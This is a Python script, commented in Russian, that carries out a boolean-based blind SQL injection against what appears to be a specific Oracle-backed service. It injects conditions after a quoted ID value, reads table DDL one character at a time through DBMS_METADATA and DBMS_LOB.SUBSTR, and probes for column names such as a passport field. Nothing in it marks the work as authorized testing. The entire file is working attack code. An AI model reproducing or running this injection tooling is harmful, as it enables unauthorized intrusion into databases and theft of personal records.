"""Примитивы чтения DDL в индексной форме.

Проверяется, что именно даёт один бит:
  * точный тест символа через DBMS_LOB.SUBSTR (VARCHAR2, без сверки CLOB);
  * диапазонный тест «символ между A и M»;
  * тест вхождения подстроки через INSTR — основа для поиска имён колонок;
  * длина DDL.

    python3 ddl_forms3.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

UNP = '100682474'


def probe(cond):
    value = "%s' AND (%s)--" % (UNP, cond)
    raw = value.encode('cp1251', 'replace')
    t0 = time.time()
    try:
        st, data = post_raw(raw)
    except Exception as exc:  # noqa: BLE001
        return {'cond': cond, 'payloadBytes': len(raw), 'error': str(exc)}
    text = data.decode('utf-8', 'replace')
    return {
        'cond': cond,
        'payloadBytes': len(raw),
        'bytes': len(data),
        'ok': '//OK[' in text,
        'sec': round(time.time() - t0, 3),
        'body': text[:200],
    }


def main():
    r = "DBMS_METADATA.GET_DDL('TABLE','REESTRFL_RN')"
    s = "DBMS_METADATA.GET_DDL('TABLE','WNS04001')"
    forms = [
        ('char_pos1_space', "DBMS_LOB.SUBSTR(%s,1,1)=' '" % r),
        ('char_pos3_C', "DBMS_LOB.SUBSTR(%s,3,1)='C'" % r),
        ('char_pos4_R', "DBMS_LOB.SUBSTR(%s,4,1)='R'" % r),
        ('char_pos2_space', "DBMS_LOB.SUBSTR(%s,2,1)=' '" % r),
        ('range_short_tbl', "DBMS_LOB.SUBSTR(%s,1,1) BETWEEN ' ' AND '~'" % s),
        ('range_short_tbl_false', "DBMS_LOB.SUBSTR(%s,1,1) BETWEEN 'A' AND 'Z'" % s),
        ('instr_create', "INSTR(%s,'CREATE TABLE')!=0" % r),
        ('instr_unp', "INSTR(%s,'\"UNP\"')!=0" % r),
        ('instr_pasp', "INSTR(%s,'\"PASP\"')!=0" % r),
        ('instr_absent', "INSTR(%s,'\"ZZZ\"')!=0" % r),
        ('instr_lparen', "INSTR(%s,'(')!=0" % r),
        ('substr_clob_cmp', "SUBSTR(%s,1,1)=' '" % r),
    ]
    out = []
    for name, cond in forms:
        res = probe(cond)
        res['name'] = name
        out.append(res)
        print('%-20s payload=%-4s resp=%-4s ok=%-5s %ss' % (
            name, res.get('payloadBytes'), res.get('bytes'), res.get('ok'), res.get('sec')), flush=True)
    with open('/vercel/share/v0-project/data/grp/ddl_forms3.json', 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
